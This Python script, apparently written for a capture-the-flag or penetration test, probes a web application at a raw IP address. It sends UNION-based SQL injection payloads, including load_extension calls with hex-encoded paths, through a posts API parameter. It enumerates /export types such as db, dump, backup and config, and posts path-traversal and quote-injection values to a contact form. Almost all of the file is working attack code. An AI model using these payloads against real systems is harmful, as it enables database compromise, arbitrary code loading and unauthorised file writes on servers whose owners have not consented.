# -*- coding: utf-8 -*-
"""Multi-probe: hash tool output, load_extension, export types, contact write, misc."""
import requests, re, json
B = "http://110.42.47.164:32092"
S = requests.Session(); S.headers.update({"Connection": "close"})

def g(path, **kw):
    for _ in range(3):
        try:
            return S.get(B + path, timeout=15, **kw)
        except Exception as e:
            err = e
    return None

def p(path, data=None, **kw):
    for _ in range(3):
        try:
            return S.post(B + path, data=data, timeout=15, **kw)
        except Exception as e:
            err = e
    return None

def short(t, n=400):
    t = re.sub(r"\s+", " ", t)
    return t[:n]

print("=== 1. /tools/hash output check")
r = g("/tools/hash", params={"algo": "md5", "s": "abc"})
print("GET md5 abc ->", r.status_code, len(r.content))
want = "900150983cd24fb0d6963f7d28e17f72"
print("contains md5(abc)?", want in r.text)
r2 = p("/tools/hash", data={"algo": "md5", "s": "abc"})
print("POST ->", r2.status_code, len(r2.content), "contains md5(abc)?", want in r2.text)
if r2.status_code == 200:
    m = re.findall(r"(?:<pre[^>]*>|<code[^>]*>|<p[^>]*>|<div[^>]*>)([^<]{4,200})", r2.text)
    print("candidate texts:", [x.strip() for x in m if x.strip()][:25])

print("\n=== 2. load_extension via omit (raw, quotes allowed)")
tests = [
    ("1) union select load_extension(0x2f746d702f7a7a),2,3,4,5,6 -- -", "load_extension hex /tmp/zz"),
    ("1) union select load_extension(0x2f7573722f6c69622f6c696273716c697465332e736f),2,3,4,5,6 -- -", "load_extension libsqlite3.so"),
    ("1) union select sqlite_version(),2,3,4,5,6 -- -", "sqlite_version control"),
    ("1) union select 'AA',2,3,4,5,6 -- -", "quote control"),
]
for payload, name in tests:
    r = g("/lp-json/lp/v2/posts", params={"omit": payload})
    print("  %-28s %s %s" % (name, r.status_code, short(r.text, 220)))

print("\n=== 3. /export type values")
for t in ["json", "csv", "xml", "html", "text", "db", "sqlite", "dump", "backup",
          "log", "config", "txt", "md", "php", "yaml", "yml", "ini", "conf"]:
    r = g("/export", params={"type": t})
    ct = r.headers.get("Content-Type", "")
    print("  %-8s %s %-28s %s" % (t, r.status_code, ct, short(r.text, 90)))

print("\n=== 4. contact write traversal / sql")
for nm in ["../../tmp/zz1", "/tmp/zz2", "zz3.txt", "a'b", "a\"b", "%00", "x y"]:
    r = p("/contact", data={"contact_name": nm, "contact_msg": "hello"})
    print("  name=%-14s %s %s" % (nm, r.status_code, short(r.text, 160)))
